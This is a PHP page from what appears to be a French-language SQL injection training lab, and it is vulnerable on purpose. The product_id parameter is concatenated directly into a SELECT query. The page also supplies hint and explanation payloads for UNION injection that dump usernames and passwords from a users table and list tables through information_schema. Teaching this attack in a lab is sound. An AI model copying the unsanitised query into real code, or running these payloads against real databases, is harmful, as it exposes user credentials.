<?php
require_once __DIR__ . '/../src/Database.php';
$pdo = Database::getConnection();

$productId = $_GET['product_id'] ?? '1';$products = [];
$error = '';$sql = "SELECT id, name, price FROM products WHERE id = $productId";

try {
    $products = $pdo->query($sql)->fetchAll();
} catch (PDOException $e) {
    $error =$e->getMessage();
}
require_once __DIR__ . '/../src/Layout.php';
Layout::renderHeader("Activité 05 — Injection UNION", "Recherche d’un produit par son identifiant", "vuln", "GET ?product_id=", "products_secure.php");
?>
<section class="card vuln-card">
        <h2>Recherche de produits — Version vulnérable</h2>
        <?php
        $hintPayloads = json_encode([
            ['label' => 'Injecter un produit fictif (3 colonnes : id, name, price)', 'value' => "-1 UNION SELECT 101, 'Produit fictif', 99.99"],
            ['label' => 'Extraire les noms d’utilisateurs depuis users', 'value' => '-1 UNION SELECT id, username, 0 FROM users'],
            ['label' => 'Extraire username:password depuis users', 'value' => "-1 UNION SELECT id, CONCAT(username, ':', password), 0 FROM users"],
            ['label' => 'Lister les tables de la base actuelle', 'value' => '-1 UNION SELECT 1, table_name, 0 FROM information_schema.tables WHERE table_schema = DATABASE()'],
        ], JSON_UNESCAPED_UNICODE);
        $explainItems = json_encode([
            [
                'title' => '1) Tester le nombre de colonnes avec une ligne fictive',
                'code' => "-1 UNION SELECT 101, 'Produit fictif', 99.99",
                'detail' => "• « -1 » garantit que id = -1 ne renvoie aucun vrai produit.\n• « UNION SELECT » exige exactement le même nombre de colonnes que la requête initiale (3 : id, name, price).\n• On injecte 3 valeurs littérales (101, 'Produit fictif', 99.99) pour vérifier quelles colonnes s'affichent à l'écran."
            ],
            [
                'title' => '2) Extraire la colonne username de users',
                'code' => '-1 UNION SELECT id, username, 0 FROM users',
                'detail' => "• Remplace les valeurs fictives par les colonnes id et username de la table users.\n• La 3e colonne (price) reçoit 0 pour respecter le format à 3 colonnes."
            ],
            [
                'title' => '3) Concaténer username et password dans une seule colonne',
                'code' => "-1 UNION SELECT id, CONCAT(username, ':', password), 0 FROM users",
                'detail' => "• CONCAT(username, ':', password) assemble deux colonnes de users dans la 2e colonne (name) affichée par l'interface, ce qui permet d'exfiltrer identifiant et mot de passe en une seule requête."
            ],
            [
                'title' => '4) Découvrir la structure de la base (information_schema)',
                'code' => '-1 UNION SELECT 1, table_name, 0 FROM information_schema.tables WHERE table_schema = DATABASE()',
                'detail' => "• information_schema.tables est le dictionnaire système de MySQL contenant les métadonnées de toutes les tables.\n• DATABASE() filtre uniquement sur la base active (sqli_lab), permettant à un attaquant de découvrir les tables (students, users, products) sans les connaître à l'avance."
            ],
        ], JSON_UNESCAPED_UNICODE);
        ?>
        <button class="hint-button" type="button"
                data-hint-title="Indice — Injection UNION (3 colonnes)"
                data-hint-target="#product_id"
                data-hint="Le SELECT original retourne 3 colonnes (id, name, price). Essayez : -1 UNION SELECT 101, 'Produit fictif', 99.99 ou -1 UNION SELECT id, username, 0 FROM users"
                data-hint-payloads="<?= htmlspecialchars($hintPayloads, ENT_QUOTES, 'UTF-8') ?>">
            Indice
        </button>
        <form method="GET">
            <label for="product_id">ID du produit</label>
            <input type="text" id="product_id" name="product_id" value="<?= htmlspecialchars($productId) ?>">
            <p class="field-note">L’ID saisi correspond directement à l’ID du produit : 1 = Clavier, 2 = Souris, 3 = Écran.</p>
            <button type="submit">Rechercher</button>
        </form>
        <h3>Requête SQL exécutée</h3>
        <pre><?= htmlspecialchars($sql) ?></pre>
        <?php if ($error !== ''): ?>
            <div class="message error"><?= htmlspecialchars($error) ?></div>
        <?php endif; ?>
        <h3>Produits trouvés</h3>
        <?php foreach ($products as$product): ?>
            <div class="product-result">
                <h3><?= htmlspecialchars($product['name']) ?></h3>
                <p>ID produit : <?= htmlspecialchars((string)$product['id']) ?></p>
                <p>Prix : <?= htmlspecialchars((string)$product['price']) ?> DA</p>
            </div>
        <?php endforeach; ?>
        <div class="explain-actions">
            <button class="explain-button" type="button"
                    data-explain-title="Explication — Injection UNION"
                    data-explain-heading="Analyse de la faille et des payloads"
                    data-explain-summary="Pourquoi c'est vulnérable :&#10;La variable $_GET['product_id'] est insérée sans filtrage dans :&#10;SELECT id, name, price FROM products WHERE id = $productId&#10;Comme la requête affiche directement les lignes retournées et ne bloque pas les mots-clés SQL, l'opérateur UNION SELECT permet de greffer les résultats d'autres tables (comme users ou information_schema)."
                    data-explain-items="<?= htmlspecialchars($explainItems, ENT_QUOTES, 'UTF-8') ?>">
                Explication
            </button>
        </div>
        <?php Layout::renderFooter(true); ?>


